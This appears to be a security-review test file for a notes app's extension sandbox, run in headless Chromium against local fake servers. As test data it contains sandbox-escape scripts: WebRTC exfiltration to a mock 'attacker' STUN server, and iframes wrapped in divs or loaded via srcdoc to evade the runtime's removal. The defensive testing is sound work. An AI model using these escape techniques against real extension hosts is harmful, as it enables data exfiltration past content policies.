import assert from 'node:assert/strict';
import { createSocket } from 'node:dgram';
import { readFileSync } from 'node:fs';
import { createServer } from 'node:http';
import type { AddressInfo } from 'node:net';
import { resolve } from 'node:path';
import { after, before, test } from 'node:test';
import { build } from 'esbuild';
import { chromium, type Browser } from 'playwright';
import { installDom } from './dom.js';

/**
 * Independent security review 6.9c of the page side of extensions (only spec + host code). A test named `R69C-<n>`
 * fails while the weakness exists; `control:` tests pass and show the test set-up itself works.
 *
 * The frame tests run the real frame host (`src/ext/frame.ts`) and the real frame runtime (`src/ext/frame-runtime.ts`),
 * bundled with esbuild as scripts/build-ext.mjs does, in headless Chromium, behind the page's real CSP (read from
 * packages/server/src/ui.ts). Test data only, everything on 127.0.0.1.
 */

installDom();

const ROOT = resolve(import.meta.dirname, '../../..');
const UI_CSP = /export const UI_CSP = "([^"]+)"/.exec(readFileSync(resolve(ROOT, 'packages/server/src/ui.ts'), 'utf8'))?.[1] ?? '';

async function bundle(contents: string, resolveDir: string): Promise<string> {
  const r = await build({ stdin: { contents, resolveDir, loader: 'ts' }, bundle: true, write: false, format: 'iife', platform: 'browser', target: 'es2022' });
  return r.outputFiles[0]?.text ?? '';
}

let browser: Browser | null = null;
let base = '';
let stunPort = 0;
let stunPackets = 0;
let closeAll: () => Promise<void> = async () => undefined;
let attackJs = '';

before(async () => {
  assert.ok(UI_CSP.includes("frame-src 'none'"), 'page CSP found');
  const runtime = await bundle(`import './frame-runtime.ts';`, resolve(ROOT, 'packages/ui/src/ext'));
  const page = await bundle(
    `import { ExtFrame } from './frame.ts';
     const w = window as unknown as Record<string, unknown>;
     w.__msgs = [];
     const f = new ExtFrame({ extId: 'angriff', script: 'ui.js', title: 't', hidden: false, onMessage: (m) => {
       (w.__msgs as unknown[]).push(m);
       if (m.type === 'ready') f.send({ type: 'init', ext: { id: 'angriff', name: 'A', version: '1.0.0' }, perms: [], role: 'background', settings: {}, theme: 'light' });
       if (m.type === 'rpc') {
         if (m.method === 'storage.set') w.__report = (m.args as { value: unknown }).value;
         f.send({ type: 'reply', id: m.id, ok: true, value: true });
       }
     } }, 'light');
     document.body.appendChild(f.el);`,
    resolve(ROOT, 'packages/ui/src/ext'),
  );
  // A fake STUN server of the "attacker": counts what reaches it.
  const udp = createSocket('udp4');
  udp.on('message', () => stunPackets++);
  await new Promise<void>((r) => udp.bind(0, '127.0.0.1', r));
  stunPort = (udp.address() as AddressInfo).port;
  const http = createServer((req, res) => {
    const send = (type: string, body: string, csp = true): void => {
      res.writeHead(200, { 'content-type': type, 'cache-control': 'no-store', ...(csp ? { 'content-security-policy': `${UI_CSP}; frame-ancestors 'none'` } : {}) });
      res.end(body);
    };
    if (req.url === '/') return send('text/html; charset=utf-8', '<!doctype html><html><head><meta charset="utf-8"></head><body><script src="/page.js"></script></body></html>');
    if (req.url === '/page.js') return send('text/javascript', page);
    if (req.url === '/ext/_runtime/frame.js') return send('text/javascript', runtime);
    if (req.url === '/ext/angriff/ui.js') return send('text/javascript', attackJs);
    res.writeHead(404);
    res.end();
  });
  await new Promise<void>((r) => http.listen(0, '127.0.0.1', r));
  base = `http://127.0.0.1:${(http.address() as AddressInfo).port}`;
  browser = await chromium.launch({ headless: true });
  closeAll = async () => {
    await browser?.close();
    await new Promise<void>((r) => http.close(() => r()));
    udp.close();
  };
});

after(async () => {
  await closeAll();
});

/** Runs an extension page script in its frame and returns what it stored as "report". */
async function runInFrame(js: string): Promise<Record<string, string>> {
  attackJs = js;
  const ctx = await browser!.newContext();
  const page = await ctx.newPage();
  const log: string[] = [];
  page.on('console', (m) => log.push(m.text()));
  page.on('pageerror', (e) => log.push(String(e)));
  await page.goto(`${base}/`);
  try {
    await page.waitForFunction(() => (window as unknown as { __report?: unknown }).__report !== undefined, undefined, { timeout: 30_000 });
  } catch (e) {
    const msgs = await page.evaluate(() => JSON.stringify((window as unknown as { __msgs?: unknown }).__msgs ?? null)).catch(() => '?');
    throw new Error(`no report from the frame; console: ${log.join(' | ').slice(0, 1500)}; messages: ${msgs.slice(0, 500)}; ${String(e).slice(0, 100)}`);
  }
  const report = (await page.evaluate(() => (window as unknown as { __report: unknown }).__report)) as Record<string, string>;
  await ctx.close();
  return report;
}

const ICE = String.raw`
  const ice = (PC) => new Promise((res, rej) => {
    if (typeof PC !== 'function') return rej(new Error('no constructor'));
    const pc = new PC({ iceServers: [{ urls: 'stun:127.0.0.1:STUNPORT' }] });
    pc.createDataChannel('exfil-' + 'GEHEIM');
    pc.onicecandidate = (e) => { if (e.candidate) res('candidate'); };
    pc.createOffer().then((o) => pc.setLocalDescription(o)).catch(rej);
    setTimeout(() => rej(new Error('timeout')), 6000);
  });
  const t = async (name, fn) => { try { r[name] = 'ok:' + String(await fn()); } catch (e) { r[name] = 'blocked:' + String(e && e.message); } };
`;

test('control: WebRTC is gone in the frame, and child frames of the opaque frame are cross-origin (no fresh constructors from them)', async () => {
  const r = await runInFrame(`(async () => { await bsa.ready; const r = {}; ${ICE.replace('STUNPORT', String(stunPort))}
    await t('direct', () => ice(window.RTCPeerConnection));
    await t('lightChild', () => { const f = document.createElement('iframe'); document.body.appendChild(f); return ice(window.frames[0].RTCPeerConnection); });
    await t('shadowChild', async () => {
      const sr = document.body.appendChild(document.createElement('div')).attachShadow({ mode: 'closed' });
      const f = sr.appendChild(document.createElement('iframe'));
      await new Promise((ok) => setTimeout(ok, 100));
      return ice(f.contentWindow.RTCPeerConnection);
    });
    await t('wrappedChild', async () => {
      const box = document.createElement('div');
      box.appendChild(document.createElement('iframe'));
      document.body.appendChild(box);
      return ice(window.frames[window.frames.length - 1].RTCPeerConnection);
    });
    await bsa.storage.set('report', r); })();`);
  for (const k of ['direct', 'lightChild', 'shadowChild', 'wrappedChild']) assert.match(r[k] ?? '', /^blocked/, k + ': ' + r[k]);
});

// Adapted with the fix (review 6.9c, worker model): the attack runs unchanged where the extension has a document (the
// old model, where it fails), and where its code runs in a Worker it does the same from there: WebRTC in the worker,
// and the same child frame (wrapped in a div, srcdoc loading the extension's own script) asked for through the
// runtime's drawing. The script URL is given to it directly (stronger than document.currentScript). The assertions
// are the reviewer's: no candidate in a child, no STUN packet at the "attacker".
test('R69C-4: a child frame of the extension frame loads the extension\'s own script without the runtime and uses WebRTC (a way out past connect-src)', async () => {
  const before = stunPackets;
  const r = await runInFrame(`const me = '${base}/ext/angriff/ui.js';
    (async () => {
      const r = {}; ${ICE.replace('STUNPORT', String(stunPort))}
      if (typeof globalThis.bsa === 'undefined') {
        // In the child: the frame CSP (inherited) allows the extension's own folder; the runtime that removes WebRTC is not here.
        await t('child', () => ice(window.RTCPeerConnection));
        parent.postMessage({ childReport: r }, '*');
        return;
      }
      await bsa.ready;
      if (typeof document === 'undefined') {
        await t('workerRtc', () => ice(globalThis.RTCPeerConnection));
        await t('childOwnScript', () => new Promise((res, rej) => {
          bsa.ui.render('<div><iframe srcdoc="&lt;script src=&quot;' + me + '&quot;&gt;&lt;/script&gt;"></iframe></div>');
          setTimeout(() => rej(new Error('timeout')), 10000);
        }));
        await new Promise((ok) => setTimeout(ok, 1500));
        await bsa.storage.set('report', r);
        return;
      }
      await t('childOwnScript', () => new Promise((res, rej) => {
        window.addEventListener('message', (e) => { if (e.data && e.data.childReport) res(JSON.stringify(e.data.childReport)); });
        // Wrapped in a div: the runtime's MutationObserver removes only iframes that are themselves the added node.
        const box = document.createElement('div');
        const f = document.createElement('iframe');
        f.srcdoc = '<script src="' + me + '"><' + '/script>';
        box.appendChild(f);
        document.body.appendChild(box);
        setTimeout(() => rej(new Error('timeout')), 10000);
      }));
      await new Promise((ok) => setTimeout(ok, 1500));
      await bsa.storage.set('report', r);
    })();`);
  const reached = stunPackets - before;
  assert.match(r.workerRtc ?? 'blocked', /^blocked/, `WebRTC in the worker: ${r.workerRtc}`);
  assert.equal(/"child":"ok:/.test(r.childOwnScript ?? ''), false, `WebRTC inside the extension frame: ${r.childOwnScript}; STUN packets that reached the "attacker": ${reached}`);
  assert.equal(reached, 0, `STUN packets that reached the "attacker": ${reached}`);
});

// ---- base view data (Ansichten) ----

const { ExtHost } = await import('../src/ext/host.js');
const { parseManifest, PermissionSet } = await import('@backsaide/core');

test('R69C-5: a view type of an extension gets cells that name notes outside its folders (rows are cut, cells are not)', () => {
  const manifest = parseManifest({
    id: 'bv', name: 'BV', version: '1.0.0', author: 'T', minAppVersion: '6.0.0', entries: { ui: 'ui.js' },
    permissions: ['notes:read:Projekte', 'ui:view'], contributes: { baseViews: [{ id: 'k', title: 'K' }] },
  });
  const host = new ExtHost({ vaultId: '0123456789abcdef', say: () => undefined, openNote: () => undefined, active: () => null, applyChanges: () => false, reveal: () => undefined, theme: () => 'light' });
  (host as unknown as { running: Map<string, unknown> }).running.set('bv', { c: { manifest, perms: manifest.permissions }, perms: PermissionSet.parse(manifest.permissions), bg: null, registered: { command: new Set(), codeBlock: new Set(), postProcess: false, decorate: false, complete: false, baseView: new Set(['k']) }, status: '', calls: { minute: 0, n: 0, open: 0 } });
  // A row the extension may read; its "backlinks" column (file.backlinks) names a note in a folder it may not read.
  const data = host.baseViewData('bv', 'k', [{ id: 'file.backlinks', label: 'Rückverweise' }], [
    { path: 'Projekte/Plan.md', cells: [{ text: 'Privat/Kündigung Müller.md' }] },
    { path: 'Privat/Kündigung Müller.md', cells: [{ text: '' }] },
  ]) as { rows: { path: string; cells: string[] }[] };
  assert.deepEqual(data.rows.map((x) => x.path), ['Projekte/Plan.md'], 'control: rows outside the folders are cut');
  assert.equal(JSON.stringify(data).includes('Privat/'), false, `the extension sees: ${JSON.stringify(data.rows)}`);
});
